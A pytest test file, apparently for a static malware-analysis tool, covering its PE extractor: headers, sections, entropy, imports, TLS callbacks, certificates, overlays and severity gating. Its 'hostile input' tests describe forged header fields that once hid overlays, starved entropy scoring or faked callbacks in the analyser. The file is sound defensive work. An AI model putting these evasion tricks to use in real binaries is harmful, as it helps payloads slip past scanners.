                     extractors=[Neither(), HashExtractor()])
    assert "TypeError" in report.errors["neither"]
    assert "RandomAccessExtractor" in report.errors["neither"]
    assert report.data["hashes"]["sha256"]


# the PE extractor
#
# v0.2's payload. The fixture tests above establish that the synthetic PE
# contains what it was built to contain; these establish that the extractor
# reports what the fixture contains. Everything here needs pefile except the
# two tests about not having it.

DROPPER_IMPORTS = {"KERNEL32.dll": ["VirtualAlloc", "LoadLibraryA", "GetProcAddress"]}


def _pe_data(path, config=None):
    report = analyse(path, config=config)
    assert "pe" not in report.errors, report.errors["pe"]
    return report.data["pe"]


def test_the_pe_extractor_declines_anything_that_is_not_a_pe(write):
    """Gating is the contract that lets a parser exist at all: it must decide
    from `ctx` rather than by opening the file and finding out."""
    report = analyse(write("a.elf", b"\x7fELF" + b"\x00" * 4096))
    assert "pe" not in report.data
    assert "pe" not in report.errors


def test_a_pe_without_pefile_is_reported_rather_than_silently_skipped(write, monkeypatch):
    """numpy's absence is allowed to be silent because it costs only speed.
    pefile's absence costs findings, so a report that omits them has to say
    so: a clean-looking report on an unparsed executable is the failure mode
    this whole rule exists to prevent."""
    monkeypatch.setattr(pe_module, "HAVE_PEFILE", False)
    report = analyse(write("a.exe", build_pe()))
    assert "pe" not in report.data
    assert "pefile" in report.errors["pe"]
    assert "ParserUnavailable" in report.errors["pe"]
    # and the rest of the run is untouched
    assert report.data["hashes"]["sha256"]
    assert report.data["filetype"]["family"] == "pe"


@needs_pefile
def test_pe_headers_reach_the_report(write):
    data = _pe_data(write("a.exe", build_pe(timestamp=1563164672)))
    assert data["pe_type"] == "PE32"
    assert data["machine_label"] == "I386"
    assert data["subsystem_label"] == "WINDOWS_CUI"
    assert data["timestamp"] == 1563164672
    assert data["timestamp_iso"].startswith("2019-07-15")
    assert data["is_dll"] is False
    assert data["entry_point_section"] == ".text"


@needs_pefile
def test_the_section_table_survives_the_round_trip(write):
    sections = [(".text", SECTION_CODE, b"\x90" * 0x400),
                (".rdata", SECTION_RDATA, b"const" * 100),
                (".evil", SECTION_RWX, os.urandom(0x400))]
    data = _pe_data(write("a.exe", build_pe(sections=sections)))
    by_name = {s["name"]: s for s in data["sections"]}
    assert list(by_name) == [".text", ".rdata", ".evil"]
    assert by_name[".text"]["executable"] and not by_name[".text"]["writable"]
    assert by_name[".rdata"]["readable"] and not by_name[".rdata"]["executable"]
    assert by_name[".evil"]["writable"] and by_name[".evil"]["executable"]


@needs_pefile
def test_per_section_entropy_separates_a_packed_section_from_a_padded_one(write):
    """The reason per-section entropy belongs to this extractor rather than to
    the entropy extractor: section boundaries do not exist until the file is
    parsed, and by then the stream phase's accumulator is gone."""
    sections = [(".text", SECTION_CODE, b"\x90" * 0x800),
                (".packed", SECTION_RWX, os.urandom(0x800))]
    data = _pe_data(write("a.exe", build_pe(sections=sections)))
    by_name = {s["name"]: s for s in data["sections"]}
    assert by_name[".packed"]["entropy_ratio"] > 0.98
    assert by_name[".text"]["entropy_ratio"] < 0.10
    assert by_name[".text"]["entropy"] == 0.0  # not -0.0, which JSON keeps


@needs_pefile
def test_a_section_too_short_to_score_reports_no_entropy_rather_than_a_guess(write):
    """The same rule the file-level extractor already follows: below roughly a
    window's worth of bytes the estimator is biased low enough to be
    misleading, so it declines instead of answering. File alignment means a
    real section is never smaller than 512 bytes, so the floor is what is
    raised here rather than the section lowered."""
    path = write("a.exe", build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 8)]))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "entropy_min_window_bytes": 4096})
    assert data["sections"][0]["entropy"] is None
    assert data["sections"][0]["entropy_ratio"] is None
    assert _pe_data(path)["sections"][0]["entropy"] is not None


@needs_pefile
def test_a_section_claiming_more_bytes_than_the_file_holds_is_scored_on_what_is_there(write):
    """A truncated sample keeps a section table that describes the file it
    used to be. Scoring the claim rather than the content would read past the
    mapping, so the extractor clips and records how much it actually scored."""
    body = build_pe(sections=[(".text", SECTION_CODE, os.urandom(0x1000))])
    data = _pe_data(write("a.exe", body[: len(body) - 0x800]))
    section = data["sections"][0]
    assert section["raw_size"] > section["scored_bytes"]
    assert section["entropy"] is not None


@needs_pefile
def test_imports_and_imphash_reach_the_report(write):
    data = _pe_data(write("a.exe", build_pe(imports=DROPPER_IMPORTS)))
    assert data["imports"] == DROPPER_IMPORTS
    assert data["import_count"] == 3
    assert data["imphash"] == _expected_imphash(DROPPER_IMPORTS)


@needs_pefile
def test_a_long_import_list_is_capped_for_display_but_not_for_imphash(write):
    """imphash is a correlation key, so it has to be computed over the whole
    table. The list in the report is for a human, so it has a ceiling, and the
    report says when it hit one."""
    names = [f"Function{n:03d}" for n in range(40)]
    path = write("a.exe", build_pe(imports={"KERNEL32.dll": names}))
    capped = _pe_data(path, config={**DEFAULT_CONFIG, "pe_max_listed_symbols": 10})
    full = _pe_data(path)
    assert len(capped["imports"]["KERNEL32.dll"]) == 10
    assert capped["imports_truncated"] is True
    assert capped["import_count"] == 40
    assert capped["imphash"] == full["imphash"]


@needs_pefile
def test_tls_callbacks_are_walked(write):
    """pefile parses the TLS directory but not the callback array it points
    at, so this walk is the extractor's own pointer arithmetic and needs its
    own fixture."""
    data = _pe_data(write("a.exe", build_pe(tls_callbacks=[0x401234, 0x401300])))
    assert data["tls_callbacks"] == [0x401234, 0x401300]


@needs_pefile
def test_the_tls_walk_is_capped_because_the_terminator_lives_in_the_file(write):
    """The array ends at a null the file supplies. A file that supplies none
    would otherwise be walked until something else stopped it."""
    path = write("a.exe", build_pe(tls_callbacks=[0x401000 + n for n in range(40)]))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_max_tls_callbacks": 5})
    assert len(data["tls_callbacks"]) == 5


@needs_pefile
def test_the_debug_directory_yields_the_pdb_path(write):
    """A build path is one of the few genuinely attributable strings in a
    stripped binary, which is why it is lifted to the top level."""
    data = _pe_data(write("a.exe", build_pe(pdb_path=r"C:\build\dropper.pdb")))
    assert data["pdb_path"] == r"C:\build\dropper.pdb"
    assert data["debug"][0]["type_label"] == "CODEVIEW"


@needs_pefile
def test_a_certificate_is_reported_as_present_and_never_as_valid(write):
    """v0.2 answers "whose name is in here" and refuses "is this trustworthy".
    The refusal is in the data, so a consumer cannot mistake one for the
    other."""
    blob = build_certificate(("Contoso Signing", "Contoso Root CA"))
    data = _pe_data(write("a.exe", build_pe(certificate=blob)))
    assert data["certificate"]["present"] is True
    assert data["certificate"]["validated"] is False
    assert data["certificate"]["common_names"] == ["Contoso Signing", "Contoso Root CA"]


@needs_pefile
def test_an_unsigned_pe_reports_an_absent_certificate_rather_than_nothing(write):
    data = _pe_data(write("a.exe", build_pe()))
    assert data["certificate"] == {"present": False, "common_names": [], "validated": False}


def test_the_common_name_scan_survives_a_blob_that_lies(write):
    """The scan reads lengths out of hostile bytes, so every truncated,
    over-long and undecodable case has to end the walk rather than raise."""
    oid = bytes.fromhex("0603550403")
    assert certificate_common_names(b"") == []
    assert certificate_common_names(oid) == []                      # ends abruptly
    assert certificate_common_names(oid + b"\x13\xff") == []        # length past the end
    assert certificate_common_names(oid + b"\x13\x40" + b"A" * 8) == []  # claims 64, has 8
    assert certificate_common_names(oid + b"\x13\x02\xff\xfe") == []     # not decodable
    assert certificate_common_names(oid + b"\x13\x03abc") == ["abc"]


@needs_pefile
def test_the_certificate_table_is_not_counted_as_an_overlay(write):
    """The format puts the signature past the last section, so a naive
    subtraction reports every signed binary as carrying an appended payload."""
    signed = _pe_data(write("signed.exe", build_pe(certificate=build_certificate())))
    assert signed["overlay"] is None

    both = _pe_data(write("both.exe", build_pe(overlay=b"P" * 5000,
                                               certificate=build_certificate())))
    assert both["overlay"]["size"] == 5000
    assert both["overlay"]["excludes_certificate"] is True


@needs_pefile
def test_the_overlay_is_measured_from_the_end_of_the_last_section(write):
    payload = os.urandom(20_000)
    data = _pe_data(write("a.exe", build_pe(imports=DROPPER_IMPORTS, overlay=payload)))
    assert data["overlay"]["size"] == len(payload)
    assert data["overlay"]["entropy_ratio"] > 0.98
    assert data["overlay"]["excludes_certificate"] is False


@needs_pefile
def test_a_region_larger_than_the_ceiling_is_marked_as_sampled(write):
    """A partial answer is fine. A partial answer that reads as a whole one is
    not, so the report carries the distinction."""
    path = write("a.exe", build_pe(sections=[(".text", SECTION_CODE, os.urandom(0x4000))]))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_region_entropy_bytes": 4096})
    assert data["sections"][0]["entropy_sampled"] is True
    assert _pe_data(path)["sections"][0]["entropy_sampled"] is False


@needs_pefile
def test_a_malformed_pe_is_reported_not_crashed(write):
    """Malformed headers are an anti-analysis technique, not an accident."""
    report = analyse(write("a.exe", b"MZ" + b"\x00" * 200))
    assert "pe" in report.errors
    assert "pe" not in report.data
    assert report.data["hashes"]["sha256"]  # the rest of the run survives


@needs_pefile
def test_one_broken_directory_does_not_cost_the_others(write, monkeypatch):
    """The pipeline isolates extractors from each other. Inside a parser the
    same argument applies one level down: an import table crafted to throw
    should not also cost the section table, the overlay and the hashes."""
    monkeypatch.setattr(PEExtractor, "_imports",
                        lambda *a, **k: (_ for _ in ()).throw(ValueError("crafted")))
    report = analyse(write("a.exe", build_pe(imports=DROPPER_IMPORTS, overlay=b"x" * 4096)))
    data = report.data["pe"]
    assert "pe" not in report.errors
    assert any("crafted" in p for p in data["parse_errors"])
    assert data["import_count"] == 0          # the default stood in
    assert [s["name"] for s in data["sections"]] == [".text", ".idata"]
    assert data["overlay"]["size"] == 4096


@needs_pefile
def test_parsing_a_pe_does_not_copy_it_into_memory(write):
    """tracemalloc cannot see mapped pages, so this does not prove the mapping
    is cheap. What it does catch is the mistake actually available here:
    calling `get_data()` on a section and scoring a whole copy of it, which is
    an ordinary Python allocation.

    Measured as a ratio rather than an absolute, for the same reason the
    streaming test is: an optional numpy adds a fixed cost on first use that
    dwarfs a bounded chunk and says nothing about whether the chunk is
    bounded. Three times the section for essentially no change in peak.
    """
    def peak_for(name, size):
        """Warm on this very path, then measure. Warming on a different file
        leaves first-touch allocations to be charged to whichever measurement
        ran first, which makes the result depend on the order of the calls and
        on whether numpy is installed rather than on the size of the sample."""
        path = write(name, build_pe(sections=[(".big", SECTION_DATA, os.urandom(size))]))
        run = lambda: analyse(path, extractors=[FileTypeExtractor(), PEExtractor()])
        run()
        tracemalloc.reset_peak()
        before, _ = tracemalloc.get_traced_memory()
        run()
        return tracemalloc.get_traced_memory()[1] - before

    tracemalloc.start()
    try:
        # Both sizes are above `pe_region_entropy_bytes`'s 1 MiB working
        # chunk, so both have reached the ceiling and the comparison measures
        # growth rather than the approach to it. A 1 MB section never fills
        # that chunk, so pairing it with an 8 MB one measured the ceiling and
        # called the difference linear - visibly so without numpy, where the
        # standard-library histogram costs more per chunk.
        small = peak_for("small.exe", 8_000_000)
        large = peak_for("large.exe", 24_000_000)
    finally:
        tracemalloc.stop()
    assert large < small * 1.3, (small, large)


@needs_pefile
def test_the_parse_phase_opens_the_sample_once_per_parser(write, monkeypatch):
    """The second open is the price the design accepted. It should not become
    a third."""
    path = write("a.exe", build_pe(imports=DROPPER_IMPORTS))
    monkeypatch.setattr(
        Path, "read_bytes",
        lambda self: pytest.fail("read_bytes loads the whole sample into memory"))
    opens = []
    original = Path.open
    monkeypatch.setattr(Path, "open", lambda self, *a, **k: (
        opens.append(self) if self == path else None, original(self, *a, **k))[1])
    analyse(path, extractors=[FileTypeExtractor(), PEExtractor()])
    assert len(opens) == 1  # pefile opens by name, not through Path.open


# PE findings
#
# The severity tiering is load-bearing rather than cosmetic: GATE_SEVERITY is
# medium, so every medium here is a new reason for this tool to exit non-zero
# in somebody's CI.

def _keys(report, severity=None):
    return {f["key"] for f in report.findings
            if severity is None or f["severity"] == severity}


@needs_pefile
def test_a_writable_executable_section_is_medium(write):
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, b"\x90" * 0x400),
                  (".evil", SECTION_RWX, b"\x90" * 0x400)])))
    assert "writable_executable_section" in _keys(report, "medium")


@needs_pefile
def test_an_entry_point_in_a_writable_section_is_medium(write):
    report = analyse(write("a.exe", build_pe(
        sections=[(".evil", SECTION_RWX, b"\x90" * 0x400)], entry_section=".evil")))
    assert "entry_point_in_writable_section" in _keys(report, "medium")


@needs_pefile
def test_a_known_packer_section_name_is_medium(write):
    report = analyse(write("a.exe", build_pe(
        sections=[("UPX0", SECTION_CODE, b"\x90" * 0x400),
                  ("UPX1", SECTION_CODE, b"\x90" * 0x400)])))
    assert "known_packer_section" in _keys(report, "medium")
    # a recognised packer name is not also merely "unusual"
    assert "nonstandard_section_name" not in _keys(report)


@needs_pefile
def test_a_section_reserving_far_more_memory_than_it_fills_is_medium(write):
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, b"\x90" * 0x100, 0x20000)])))
    assert "virtual_size_mismatch" in _keys(report, "medium")


@needs_pefile
def test_no_imports_at_all_is_medium_and_a_thin_table_is_low(write):
    stripped = analyse(write("a.exe", build_pe()))
    assert "no_imports" in _keys(stripped, "medium")

    thin = analyse(write("b.exe", build_pe(imports={"KERNEL32.dll": ["ExitProcess"]})))
    assert "few_imports" in _keys(thin, "low")
    assert "no_imports" not in _keys(thin)


@needs_pefile
def test_a_stripped_or_forged_timestamp_is_low(write):
    assert "implausible_timestamp" in _keys(
        analyse(write("zero.exe", build_pe(timestamp=0))), "low")
    assert "implausible_timestamp" in _keys(
        analyse(write("future.exe", build_pe(timestamp=4_000_000_000))), "low")
    assert "implausible_timestamp" not in _keys(
        analyse(write("normal.exe", build_pe(timestamp=1563164672))))


@needs_pefile
def test_a_large_overlay_is_low_and_a_small_one_is_only_information(write):
    big = analyse(write("big.exe", build_pe(overlay=os.urandom(2_000_000))))
    assert "large_overlay" in _keys(big, "low")

    small = analyse(write("small.exe", build_pe(overlay=b"note" * 64)))
    assert "overlay_present" in _keys(small, "info")
    assert "large_overlay" not in _keys(small)


@needs_pefile
def test_tls_callbacks_are_low_because_they_run_before_the_entry_point(write):
    report = analyse(write("a.exe", build_pe(tls_callbacks=[0x401234])))
    assert "tls_callbacks_present" in _keys(report, "low")


@needs_pefile
def test_a_present_signature_is_information_and_says_it_was_not_checked(write):
    report = analyse(write("a.exe", build_pe(certificate=build_certificate())))
    finding = next(f for f in report.findings if f["key"] == "signature_present")
    assert finding["severity"] == "info"
    assert "validates" in finding["detail"]


@needs_pefile
def test_nothing_the_pe_extractor_raises_is_high(write):
    """Stated in the design and worth pinning, because the temptation to
    promote a packer detection to high is permanent. Packing is not deception:
    it is the normal state of most commercial installers, and `high` is
    reserved for content that lies about what it is."""
    worst = build_pe(
        sections=[("UPX0", SECTION_RWX, os.urandom(0x800), 0x40000),
                  ("UPX1", SECTION_RWX, os.urandom(0x800))],
        timestamp=0, overlay=os.urandom(2_000_000), tls_callbacks=[0x401234],
        entry_section="UPX0", certificate=build_certificate())
    report = analyse(write("worst.exe", worst))
    pe_findings = [f for f in report.findings if f["extractor"] == "pe"]
    assert pe_findings
    assert not [f for f in pe_findings if f["severity"] == "high"]
    assert report.severity == "medium"


@needs_pefile
def test_a_benign_looking_pe_raises_nothing_alarming(write):
    """The other half of the tiering: an ordinary binary should not arrive
    covered in mediums, or the gate is useless."""
    benign = build_pe(
        sections=[(".text", SECTION_CODE, b"\x90" * 0x800),
                  (".rdata", SECTION_RDATA, b"string data " * 200),
                  (".data", SECTION_DATA, b"\x00" * 0x400)],
        imports={"KERNEL32.dll": ["CreateFileA", "WriteFile", "CloseHandle",
                                  "GetLastError", "ExitProcess"],
                 "USER32.dll": ["MessageBoxA", "LoadStringA"]},
        timestamp=1563164672)
    report = analyse(write("benign.exe", benign))
    assert _keys(report, "medium") == set()
    assert _keys(report, "high") == set()


# fuzzy hashing moved to the random-access phase

def test_the_stream_phase_no_longer_touches_the_disk(write):
    """ssdeep was the one component reading the sample a second time from
    inside the phase whose promise was that nothing did."""
    report = analyse(write("a.bin", b"hello world" * 500),
                     extractors=[HashExtractor()])
    assert "ssdeep" not in report.data["hashes"]
    assert set(report.data["hashes"]) == {"md5", "sha1", "sha256"}


def test_a_missing_fuzzy_hash_is_data_rather_than_an_error(write):
    """The asymmetry with pefile is deliberate. A missing parser removes
    findings and must be reported as a failure; a missing fuzzy hash removes a
    correlation key nothing in this release consumes, and reporting it as a
    failure would teach an analyst to skim past `report.errors`."""
    report = analyse(write("a.bin", b"hello world" * 500),
                     extractors=[FuzzyHashExtractor()])
    assert not report.errors
    data = report.data["fuzzy"]
    assert data["available"] is extractors_module.HAVE_SSDEEP
    if not extractors_module.HAVE_SSDEEP:
        assert data["ssdeep"] is None


@needs_pefile
def test_the_default_extractors_carry_both_random_access_kinds(write):
    report = analyse(write("a.exe", build_pe(imports=DROPPER_IMPORTS)))
    assert "pe" in report.data
    assert "fuzzy" in report.data


# hostile input
#
# One test per defect found by adversarially fuzzing the PE extractor after it
# was written. Every one of these files parses cleanly and reports something
# false or expensive; each is a single forged field in an otherwise valid PE,
# which is what "the input is hostile by assumption" means in practice.

def _patch(body, offset, value, fmt="<I"):
    """Overwrite one field in a built PE, leaving everything else valid."""
    out = bytearray(body)
    struct.pack_into(fmt, out, offset, value)
    return bytes(out)


def _directory_offset(index):
    """File offset of one data directory entry, for a fixture from build_pe."""
    return PE_HEADER_OFFSET + 4 + 20 + 96 + index * 8


def _debug_entry_offset(body):
    """File offset of the fixture's single IMAGE_DEBUG_DIRECTORY entry."""
    rva, _ = struct.unpack("<II", body[_directory_offset(6):_directory_offset(6) + 8])
    return next(s[2] for s in _fixture_sections(body) if s[1] == rva)


def _fixture_sections(body):
    """(name, rva, raw_pointer) for each section in a fixture."""
    count = struct.unpack("<H", body[PE_HEADER_OFFSET + 6:PE_HEADER_OFFSET + 8])[0]
    base = PE_HEADER_OFFSET + 4 + 20 + 224
    out = []
    for index in range(count):
        entry = body[base + index * 40: base + (index + 1) * 40]
        name = entry[:8].rstrip(b"\x00").decode()
        out.append((name, struct.unpack("<I", entry[12:16])[0],
                    struct.unpack("<I", entry[20:24])[0]))
    return out


@needs_pefile
def test_a_forged_pdb_length_cannot_pull_the_whole_sample_into_the_report(write):
    """A CodeView record's path is whatever follows a fixed prefix, and its
    length is a field in the file. pefile sizes its read from that field, so
    one DWORD turned a build path into a copy of the sample: a 40 MB file
    produced a 40 MB string and an 84 MB report with no error raised. The
    directory is walked here instead, and every read is given a length.

    `SizeOfData` is set to exactly the bytes remaining after the CodeView
    record, not to the file length. A larger value makes pefile's own unpack
    fail for an unrelated reason, so the test would pass against the unfixed
    code and pin nothing.
    """
    body = build_pe(pdb_path=r"C:\build\dropper.pdb", overlay=os.urandom(4_000_000))
    entry = _debug_entry_offset(body)
    record = entry + 28  # the CodeView record follows the directory entry
    hostile = _patch(body, entry + 16, len(body) - record)  # SizeOfData
    data = _pe_data(write("a.exe", hostile))
    assert data["pdb_path"] == r"C:\build\dropper.pdb"
    assert len(json.dumps(data)) < 100_000


@needs_pefile
def test_a_debug_record_reachable_only_by_file_pointer_is_still_read(write):
    """The entry carries both an RVA and a file pointer to the same bytes. A
    debug record is not required to be mapped, and reading only the RVA hands
    a one-DWORD eraser for the build path, which is one of the few
    attributable strings a stripped binary has."""
    body = build_pe(pdb_path=r"C:\build\dropper.pdb")
    hostile = _patch(body, _debug_entry_offset(body) + 20, 0)  # AddressOfRawData
    assert _pe_data(write("a.exe", hostile))["pdb_path"] == r"C:\build\dropper.pdb"


@needs_pefile
def test_a_tls_pointer_inside_the_image_but_in_no_section_invents_nothing(write):
    """Checking the RVA against `SizeOfImage` is not enough, because
    `SizeOfImage` is also a field in the file. An RVA inside the declared
    image but covered by no section falls through `pefile.get_data` to being
    treated as a raw file offset, which on a file with an overlay returned
    sixty-four callbacks read straight out of the appended payload."""
    body = build_pe(tls_callbacks=[0x401234], overlay=bytes(range(256)) * 512)
    tls_rva = struct.unpack("<I", body[_directory_offset(9):_directory_offset(9) + 4])[0]
    pointer = next(s[2] for s in _fixture_sections(body) if s[1] == tls_rva)
    hostile = _patch(_patch(body, PE_HEADER_OFFSET + 24 + 56, 0x10000000),  # SizeOfImage
                     pointer + 12, 0x400000 + 67584)                       # callbacks
    report = analyse(write("a.exe", hostile))
    assert report.data["pe"]["tls_callbacks"] == []
    assert "tls_callbacks_present" not in _keys(report)


@needs_pefile
def test_a_zeroed_size_of_headers_does_not_reopen_the_tls_walk(write):
    """The first guard was written against `SizeOfHeaders`, which is a field
    in the file, so zeroing it restored the original defect exactly."""
    body = build_pe(tls_callbacks=[0x401234])
    tls_rva = struct.unpack("<I", body[_directory_offset(9):_directory_offset(9) + 4])[0]
    pointer = next(s[2] for s in _fixture_sections(body) if s[1] == tls_rva)
    hostile = _patch(_patch(body, PE_HEADER_OFFSET + 24 + 60, 0),  # SizeOfHeaders
                     pointer + 12, 0x400000)                       # callbacks at rva 0
    assert _pe_data(write("a.exe", hostile))["tls_callbacks"] == []


@needs_pefile
def test_the_entropy_budget_cannot_be_evaded_by_reordering_the_section_table(write):
    """Spending the budget in table order lets a file starve a section by
    putting it last. Section order has no effect on loading, so that is a free
    evasion: move the packed section to the end and it is never scored."""
    packed = (".packed", SECTION_RWX, os.urandom(0x4000))
    filler = [(f".f{n}", SECTION_CODE, b"\x90" * 0x4000) for n in range(6)]
    config = {**DEFAULT_CONFIG, "pe_entropy_budget_bytes": 0x6000}

    first = _pe_data(write("a.exe", build_pe(sections=[packed] + filler)), config)
    last = _pe_data(write("b.exe", build_pe(sections=filler + [packed])), config)

    def packed_section(data):
        return next(s for s in data["sections"] if s["name"] == ".packed")

    assert packed_section(first)["entropy_ratio"] is not None
    # byte for byte, not merely "both got scored". A one-byte difference in
    # the grant moves the entropy figure in its fourth decimal place, which
    # makes the table order observable in the report.
    assert packed_section(first)["scored_bytes"] == packed_section(last)["scored_bytes"]
    assert packed_section(first)["entropy_ratio"] == packed_section(last)["entropy_ratio"]


@needs_pefile
def test_a_starved_section_declines_rather_than_scoring_a_handful_of_bytes(write):
    """Scoring 64 bytes of a 16 MB section produces a ratio above 1.0, because
    the reference model is out of range below about 128 bytes. That was a
    `medium` finding, and a non-zero exit, bought with a forged size field."""
    sections = [(f".s{n}", SECTION_CODE, os.urandom(0x2000)) for n in range(4)]
    path = write("a.exe", build_pe(sections=sections))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_entropy_budget_bytes": 600})
    starved = [s for s in data["sections"] if s["entropy_skipped"] == "budget_exhausted"]
    assert starved
    assert all(s["entropy"] is None and s["scored_bytes"] == 0 for s in starved)
    assert all((s["entropy_ratio"] or 0) <= 1.05 for s in data["sections"])


@needs_pefile
def test_an_exhausted_entropy_budget_is_reported_rather_than_read_as_absence(write):
    """A starved section used to be byte-identical in the report to a section
    that was empty or pointed past the end of the file. That is the same
    failure `entropy_sampled` and `scan_truncated` exist to prevent."""
    sections = [(f".s{n}", SECTION_CODE, os.urandom(0x2000)) for n in range(4)]
    report = analyse(write("a.exe", build_pe(sections=sections)),
                     config={**DEFAULT_CONFIG, "pe_entropy_budget_bytes": 600})
    assert any("budget" in note for note in report.data["pe"]["parse_errors"])
    assert "budget" in cli.render_human(report)


def test_the_entropy_budget_is_shared_by_size_not_by_position():
    share = base_module._share_budget
    assert share([100, 100, 100], 300) == [100, 100, 100]
    assert share([100, 100, 100], 30) == [10, 10, 10]
    # a small claim leaves its remainder to the others
    assert share([10, 1000, 1000], 210) == [10, 100, 100]
    # and the result does not depend on the order the claims arrive in
    assert share([1000, 10, 1000], 210) == [100, 10, 100]
    assert share([], 100) == []

    # equal claims get byte-identical grants even when the budget does not
    # divide evenly, because a remainder handed to whoever came last makes
    # the order observable
    assert share([16384] * 7, 0x6000) == [3510] * 7
    for wants in ([5, 5, 5, 5], [100, 7, 100, 7, 100], [1] * 9, [3, 3, 999]):
        for budget in (0, 1, 13, 97, 1000):
            grants = share(wants, budget)
            assert sum(grants) <= budget
            assert all(g <= w for g, w in zip(grants, wants))
            by_want = {}
            for want, grant in zip(wants, grants):
                by_want.setdefault(want, set()).add(grant)
            assert all(len(v) == 1 for v in by_want.values()), (wants, budget, grants)


def test_every_pefile_warning_reaches_the_human_output(write):
    """A fixed key printed the first warning and dropped the rest, and a
    malformed PE routinely produces five or more distinct ones."""
    report = analyse(write("a.bin", b"hello"), extractors=[HashExtractor()])
    report.data["pe"] = {"warnings": ["first", "second", "third"]}
    rendered = cli.render_human(report)
    assert all(w in rendered for w in ("first", "second", "third"))


@needs_pefile
def test_the_section_table_cannot_multiply_the_entropy_ceiling(write):
    """`pe_region_entropy_bytes` bounds one region; the number of regions is a
    field in the file. Two thousand sections each claiming the whole file took
    75 seconds against 0.3 for a normal sample of the same size, so the budget
    is spent across the table rather than granted to each section."""
    import time as _time
    sections = [(f".s{n:04d}", SECTION_CODE, os.urandom(0x200)) for n in range(64)]
    path = write("many.exe", build_pe(sections=sections))
    started = _time.monotonic()
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_entropy_budget_bytes": 8192,
                                  "entropy_min_window_bytes": 256})
    assert _time.monotonic() - started < 10
    scored = sum(s["scored_bytes"] for s in data["sections"])
    assert scored <= 8192, scored
    # and the sections past the budget decline rather than guess
    assert any(s["entropy"] is None for s in data["sections"])


@needs_pefile
def test_a_tls_pointer_below_the_image_base_invents_no_callbacks(write):
    """`AddressOfCallBacks` minus `ImageBase` can be negative, and
    `pefile.get_data` resolves a negative RVA by slicing backwards from the
    end of the header buffer. That returned DOS-stub and section-table bytes
    dressed as callback addresses, and each one earned a finding."""
    body = build_pe(tls_callbacks=[0x401234])
    tls_rva = struct.unpack("<I", body[_directory_offset(9):_directory_offset(9) + 4])[0]
    pointer = next(s[2] for s in _fixture_sections(body) if s[1] == tls_rva)
    for address in (0x400000, 0x400000 - 96, 0x400000 - 132, 0x3FFFFF, 0xFFFFFFFF):
        hostile = _patch(body, pointer + 12, address)  # AddressOfCallBacks
        report = analyse(write("a.exe", hostile))
        data = report.data["pe"]
        assert data["tls_callbacks"] == [], (address, data["tls_callbacks"])
        assert "tls_callbacks_present" not in _keys(report)


@needs_pefile
def test_a_forged_security_directory_cannot_erase_the_overlay(write):
    """The certificate is subtracted from the overlay because the format puts
    it past the last section. A security directory claiming to start at the
    headers and run to the end of the file therefore deleted the overlay from
    the report: a dropper's payload hidden for the price of two DWORDs."""
    body = build_pe(overlay=os.urandom(3_000_000))
    hostile = _patch(_patch(body, _directory_offset(4), 0x40),
                     _directory_offset(4) + 4, len(body) - 0x40)
    report = analyse(write("a.exe", hostile))
    assert report.data["pe"]["overlay"]["size"] == 3_000_000
    assert "large_overlay" in _keys(report, "low")


@needs_pefile
def test_an_unreadable_import_table_is_not_reported_as_having_no_imports(write):
    """"No imports" and "an import table I could not follow" are different
    facts, and only the first is evidence of a self-loading binary. pefile
    signals the second with a warning and no parsed directory, which looked
    identical to the first: a forged import RVA bought a medium finding, and
    the gate exits non-zero on a medium."""
    body = build_pe(imports=DROPPER_IMPORTS)
    hostile = _patch(body, _directory_offset(1), 0xFFFFFFFF)
    report = analyse(write("a.exe", hostile))
    assert "no_imports" not in _keys(report)
    assert report.data["pe"]["imports_parsed"] is False
    # and the failure to look is on the report rather than swallowed
    assert report.data["pe"]["warnings"]


@needs_pefile
def test_a_truly_stripped_import_table_is_still_reported(write):
    """The other side of the gate above: a file that genuinely imports nothing
    must still earn the finding, or the fix has removed the check."""
    report = analyse(write("a.exe", build_pe()))
    assert report.data["pe"]["imports_parsed"] is True
    assert "no_imports" in _keys(report, "medium")


@needs_pefile
def test_a_certificate_scan_that_stopped_early_says_so(write):
    """`region_entropy` marks a sampled figure; the certificate scan had no
    equivalent, so a name past the ceiling was indistinguishable from no name."""
    blob = build_certificate(("Front Name",)) + b"\x00" * 50_000 + \
        build_certificate(("Hidden Name",))
    path = write("a.exe", build_pe(certificate=blob))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_max_certificate_bytes": 4096})
    assert data["certificate"]["common_names"] == ["Front Name"]
    assert data["certificate"]["scan_truncated"] is True
    assert data["certificate"]["scanned_bytes"] == 4096
    assert _pe_data(path)["certificate"]["scan_truncated"] is False


@needs_pefile
def test_scored_bytes_reports_what_was_read_not_what_was_claimed(write):
    """It was computed before the ceiling was applied, so a capped region
    recorded a byte count nobody had read."""
    path = write("a.exe", build_pe(sections=[(".text", SECTION_CODE, os.urandom(0x4000))]))
    data = _pe_data(path, config={**DEFAULT_CONFIG, "pe_region_entropy_bytes": 4096})
    section = data["sections"][0]
    assert section["scored_bytes"] == 4096
    assert section["entropy_sampled"] is True


def test_region_entropy_declines_a_region_it_could_not_read(write):
    """Zero is the entropy of a flat region. A region that was never read is
    not a flat region, and returning 0.0 for one made an unreadable section
    indistinguishable from a padded one."""
    data = b"hello world" * 100
    assert extractors_module.region_entropy(data, 0, 0, 4096) == (None, None, False, 0)
    assert extractors_module.region_entropy(data, 0, -5, 4096) == (None, None, False, 0)
    assert extractors_module.region_entropy(data, -1, 10, 4096) == (None, None, False, 0)
    assert extractors_module.region_entropy(data, 10_000, 500, 4096) == (None, None, False, 0)
    assert extractors_module.region_entropy(data, 0, 10, 0) == (None, None, False, 0)
    # a region that runs off the end scores the part that exists, and says so
    entropy, ratio, sampled, scored = extractors_module.region_entropy(data, 1000, 500, 4096)
    assert entropy is not None and sampled is True and scored == len(data) - 1000


@needs_pefile
def test_incomplete_analysis_reaches_the_human_output(write):
    """`parse_errors` and pefile's warnings were written into the report and
    rendered nowhere, so a file that defeated a directory printed as a clean
    scan with no findings."""
    body = build_pe(imports=DROPPER_IMPORTS)
    report = analyse(write("a.exe", _patch(body, _directory_offset(1), 0xFFFFFFFF)))
    rendered = cli.render_human(report)
    assert "incomplete:" in rendered
    assert "pe.warning" in rendered


